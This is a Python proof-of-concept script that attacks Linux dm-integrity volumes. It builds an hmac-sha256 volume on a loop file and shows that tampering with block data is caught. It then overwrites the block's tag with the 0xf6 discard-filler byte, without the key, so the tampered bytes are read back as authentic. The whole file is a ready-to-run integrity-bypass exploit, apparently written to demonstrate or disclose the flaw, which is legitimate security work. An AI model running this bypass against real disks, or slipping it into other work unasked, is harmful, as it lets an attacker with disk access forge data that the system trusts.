#!/usr/bin/env python3
import os, subprocess, sys
from pathlib import Path

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import dm_integrity as dmi

IMG      = Path(os.environ.get("IMG", "int.img"))
KEY      = Path(os.environ.get("KEY", "/tmp/integrity.key"))
NAME     = os.environ.get("NAME", "discard0")
SIZE_MB  = int(os.environ.get("SIZE_MB", 64))
ALG      = os.environ.get("ALG", "hmac-sha256")
KEY_SIZE = int(os.environ.get("KEY_SIZE", 32))

PATCH_DATA      = b"PWNED-BY-HOST: keyless discard-filler tamper, no integrity key"
PATCH_DATA_SIZE = len(PATCH_DATA)
DISCARD_FILLER  = 0xf6

SEP = "═" * 68


def sh(*cmd, **kw):
    return subprocess.run(cmd, check=True, **kw)


def section(title):
    print(); print(SEP); print(f" {title}"); print(SEP)


def patch(off, data, what):
    with open(IMG, "r+b") as f:
        f.seek(off); f.write(data); f.flush(); os.fsync(f.fileno())
    print(f"  {what} @ 0x{off:x}")


def wipe():
    if subprocess.run(["sudo", "dmsetup", "info", NAME],
                      capture_output=True).returncode == 0:
        sh("sudo", "integritysetup", "close", NAME)
    if IMG.exists():
        out = subprocess.run(["losetup", "-j", str(IMG.resolve())],
                             capture_output=True, text=True).stdout
        for line in out.splitlines():
            sh("sudo", "losetup", "-d", line.split(":", 1)[0])
        IMG.unlink()


def init():
    print(f"→ creating {IMG} ({SIZE_MB} MiB)")
    with open(IMG, "wb") as f:
        f.truncate(SIZE_MB * 1024 * 1024)
    if not KEY.exists():
        print(f"→ generating {KEY} ({KEY_SIZE} bytes — the victim's key; the attack uses NO key)")
        KEY.write_bytes(os.urandom(KEY_SIZE)); KEY.chmod(0o600)
    print(f"→ integritysetup format ({ALG}, 4096-byte blocks; wipe writes a VALID tag per block)")
    sh("sudo", "integritysetup", "format", str(IMG),
       "--integrity", ALG,
       "--integrity-key-file", str(KEY),
       "--integrity-key-size", str(KEY_SIZE),
       "--sector-size", "4096",
       input=b"YES\n")


def read_block_0(loop, keep_open=False):
    sh("sudo", "integritysetup", "open", loop, NAME,
       "--integrity", ALG, "--integrity-key-file", str(KEY),
       "--integrity-key-size", str(KEY_SIZE),
       "--integrity-no-journal", "--allow-discards",
       capture_output=True)
    rc = subprocess.run(
        ["sudo", "dd", f"if=/dev/mapper/{NAME}", "of=/dev/null",
         "bs=4096", "count=1", "status=none"], capture_output=True).returncode
    if not keep_open:
        subprocess.run(["sudo", "integritysetup", "close", NAME], capture_output=True)
    return rc


def main():
    sys.stdout.reconfigure(line_buffering=True)
    sh("sudo", "true")

    section("1/3  wipe + init: hmac-sha256 dm-integrity volume on a loop file")
    wipe(); init()
    L = dmi.compute_layout(dmi.read_sb(IMG))
    data0, tag0 = dmi.block_locations(L, 0)
    print(f"  block 0: data @ 0x{data0:x}   tag @ 0x{tag0:x} ({L['tag_size']} bytes)")

    loop = subprocess.check_output(
        ["sudo", "losetup", "-f", "--show", str(IMG.resolve())], text=True).strip()
    try:
        section("2/3  DETECTION: corrupt block 0 data, leave its tag STALE → expect EIO")
        patch(data0, PATCH_DATA, f"overwrote block 0 data with {PATCH_DATA!r}")
        if read_block_0(loop) == 0:
            sys.exit("✗ read unexpectedly SUCCEEDED — detection failed")
        print("  ✓ read of /dev/mapper EIO'd — the stale HMAC caught the tamper")

        section("3/3  BYPASS: stamp tag 0 with 0xf6 (DISCARD_FILLER), NO key → expect OK")
        patch(tag0, bytes([DISCARD_FILLER]) * L["tag_size"],
              f"stamped tag with 0x{DISCARD_FILLER:02x} × {L['tag_size']}")
        if read_block_0(loop, keep_open=True) != 0:
            sys.exit("✗ read EIO'd — bypass failed")
        print("  ✓ read SUCCEEDED — the all-0xf6 tag read back as 'discarded', no verify")

        out = subprocess.check_output(
            ["sudo", "dd", f"if=/dev/mapper/{NAME}",
             "bs=1", f"count={PATCH_DATA_SIZE}", "status=none"])
        print(f"  served ascii : " + "".join(chr(b) if 32 <= b < 127 else "." for b in out))
        print("  → attacker's tampered bytes served as authentic, keyless")
        subprocess.run(["sudo", "integritysetup", "close", NAME], capture_output=True)
    finally:
        subprocess.run(["sudo", "integritysetup", "close", NAME], capture_output=True)
        subprocess.run(["sudo", "losetup", "-d", loop], capture_output=True)


if __name__ == "__main__":
    main()
